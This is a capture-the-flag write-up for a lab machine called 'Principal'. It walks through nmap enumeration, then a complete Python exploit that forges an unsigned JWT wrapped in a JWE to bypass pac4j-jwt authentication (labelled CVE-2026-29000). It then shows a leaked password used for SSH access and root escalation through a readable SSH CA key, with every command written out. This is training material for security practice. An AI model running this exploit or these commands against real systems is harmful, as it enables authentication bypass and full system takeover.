# Principal.htb — Writeup

## Standard Enumeration

### Nmap

```bash
$ sudo nmap -sCV -p- 10.129.229.5
<....>
PORT     STATE SERVICE    VERSION
22/tcp   open  ssh        OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 b0:a0:ca:46:bc:c2:cd:7e:10:05:05:2a:b8:c9:48:91 (ECDSA)
|_  256 e8:a4:9d:bf:c1:b6:2a:37:93:40:d0:78:00:f5:5f:d9 (ED25519)
8080/tcp open  http-proxy Jetty
|_http-server-header: Jetty
| fingerprint-strings:
|   FourOhFourRequest:
|     HTTP/1.1 404 Not Found
|     Date: Sun, 03 May 2026 13:52:45 GMT
|     Server: Jetty
|     X-Powered-By: pac4j-jwt/6.0.3
|     Cache-Control: must-revalidate,no-cache,no-store
|     Content-Type: application/json
|     {"timestamp":"2026-05-03T13:52:45.647+00:00","status":404,"error":"Not Found","path":"/nice%20ports%2C/Tri%6Eity.txt%2ebak"}
<....>
```

Two open ports: SSH on port 22 and a web application on port 8080 running Jetty.
Notable header: `X-Powered-By: pac4j-jwt/6.0.3`

---

## Web Application

### Manual Enumeration

After a quick analysis of the web app on port 8080, we are redirected to a `/login` page
for an internal platform called "Principal". The pac4j version is also displayed on this page: **v1.2.0**.

With a login page, I first checked if a `/register` page existed — 404.

![Login page](https://github.com/user-attachments/assets/86dc3cc9-84c4-4f54-bf48-c8b15cbdc180)

Default credentials `admin:admin` did not work.

![Failed login](https://github.com/user-attachments/assets/cda5ba12-71c8-46ad-9a27-23453298cb60)

A `/dashboard` page exists but is empty.

Knowing the app uses pac4j v1.2.0, a quick search reveals this version is linked to **CVE-2026-29000**.

---

### Exploiting CVE-2026-29000

#### Overview

CVE-2026-29000 is a critical vulnerability (CVSS 10.0) in the pac4j-jwt library.
It stems from improper validation logic in the `JwtAuthenticator` when handling nested (encrypted) tokens.

While pac4j correctly decrypts a JWE (JSON Web Encryption) token using the server's key,
it fails to enforce signature verification on the inner JWT.
This allows an attacker to wrap an unsigned JWT (`{"alg": "none"}`) inside a valid JWE wrapper.
The server decrypts the JWE, trusts the inner payload, and grants access.

#### Steps to Reproduce

1. **Key Discovery** — Retrieve the target's public RSA key via `/api/auth/jwks`
2. **Inner Token Forgery** — Craft an unsigned JWT with `alg: none` and administrative claims
3. **Encryption Wrapping** — Encrypt the forged JWT into a JWE container using the retrieved public key
4. **Exploitation** — Send the forged JWE to a protected endpoint to verify unauthorized access

I wrote a Python script to automate the exploit:

```python
import time
from jwcrypto import jwk, jwe
import requests, base64
import json

TARGET = "http://principal.htb:8080"


def key_rsa():
    # récupération de la clé publique
    r = requests.get(f"{TARGET}/api/auth/jwks")
    jwks = r.json()
    key = jwk.JWK.from_json(json.dumps(jwks["keys"][0]))
    print(f"[+] clé publique récupérée: {key}")
    return key


def forge_jwt():
    # forge un faux JWT bypass avec {"alg": "none"}
    now = int(time.time())
    payload = {
        "sub": "admin",
        "role": "ROLE_ADMIN",
        "iss": "principal-platform",
        "iat": now,
        "exp": now + 3600
    }
    header = {"alg": "none", "typ": "JWT"}

    def b64(data):
        return base64.urlsafe_b64encode(json.dumps(data).encode()).rstrip(b'=').decode()

    JWT = f"{b64(header)}.{b64(payload)}."
    print(f"[+] JWT forgé: {JWT}")
    return JWT


def forge_jwe(pub_key, JWT):
    # chiffre le JWT dans un conteneur JWE valide
    token = jwe.JWE(
        plaintext=JWT.encode(),
        protected=json.dumps({
            "alg": "RSA-OAEP",
            "enc": "A256GCM",
            "typ": "JWE"
        }))
    token.add_recipient(pub_key)
    result = token.serialize(compact=True)
    print(f"[+] JWE forgé: {result}")
    return result


def exploit(jwe_token):
    # envoie le token forgé
    headers = {"Authorization": f"Bearer {jwe_token}"}
    r = requests.get(f"{TARGET}/api/dashboard", headers=headers)
    print(f"[+] Response:")
    print(r.status_code, r.text)


if __name__ == "__main__":
    print("==== CVE-2026-29000 exploit ====")
    pub_key = key_rsa()
    JWT = forge_jwt()
    jwe_token = forge_jwe(pub_key, JWT)
    exploit(jwe_token)
```

![Exploit result](https://github.com/user-attachments/assets/c27a490f-4de3-4a2f-b6a0-fbe98a9f602c)

Since the dashboard was empty, I suspected an API endpoint listing users.
`/api/dashboard` returned a user list along with an interesting message:

- **admin**
- **amorales**
- **jthompson**
- **kkumar**
- **svc-deploy**
- *"SSH CA keys have been rotated. All deploy certificates issued before Dec 1 are revoked."*

Enumerating common API paths, we find `/api/settings`:

![API settings](https://github.com/user-attachments/assets/e63fd75f-3927-45b0-8406-23fc2a36dcbf)

The key `"encryptionKey":"D3pl0y_$$H_Now42!"` looks like a password — especially combined with the `svc-deploy` username.

Testing `svc-deploy:D3pl0y_$$H_Now42!` over SSH gives us a shell as `svc-deploy`.

![SSH shell](https://github.com/user-attachments/assets/c8b1c977-a130-4fdb-89a9-01690ae590df)

---

## Privilege Escalation

`svc-deploy` belongs to a custom group `deployers (1001)`:

```bash
svc-deploy@principal:~$ id
uid=1001(svc-deploy) gid=1002(svc-deploy) groups=1002(svc-deploy),1001(deployers)
```

Searching for files accessible by this group:

```bash
svc-deploy@principal:~$ find / -group deployers 2>/dev/null
/etc/ssh/sshd_config.d/60-principal.conf
/opt/principal/ssh
/opt/principal/ssh/README.txt
/opt/principal/ssh/ca
```

We have access to the **SSH CA private key** — which can be used to sign any SSH certificate.

### Exploit

```bash
# Copie la clé CA dans /tmp
cp /opt/principal/ssh/ca /tmp/ca_key
chmod 600 /tmp/ca_key

# Génère une paire de clés SSH
ssh-keygen -t rsa -f /tmp/root_key -N ""

# Signe la clé publique avec la CA pour root
ssh-keygen -s /tmp/ca_key -I "root_cert" -n root -V +1h /tmp/root_key.pub

# Connexion en root
svc-deploy@principal:~$ ssh -i /tmp/root_key root@127.0.0.1
```

```bash
root@principal:~# id
uid=0(root) gid=0(root) groups=0(root)
```

---

## Conclusion

This machine highlights two important security concepts:

- The importance of validating the **entire JWT verification chain**, not just decryption
- The risks of **SSH CA keys** with poorly restricted group permissions

**Difficulty:** Medium
**Tags:** `CVE` `JWT` `JWE` `alg:none` `SSH Certificate Authority` `Privilege Escalation`






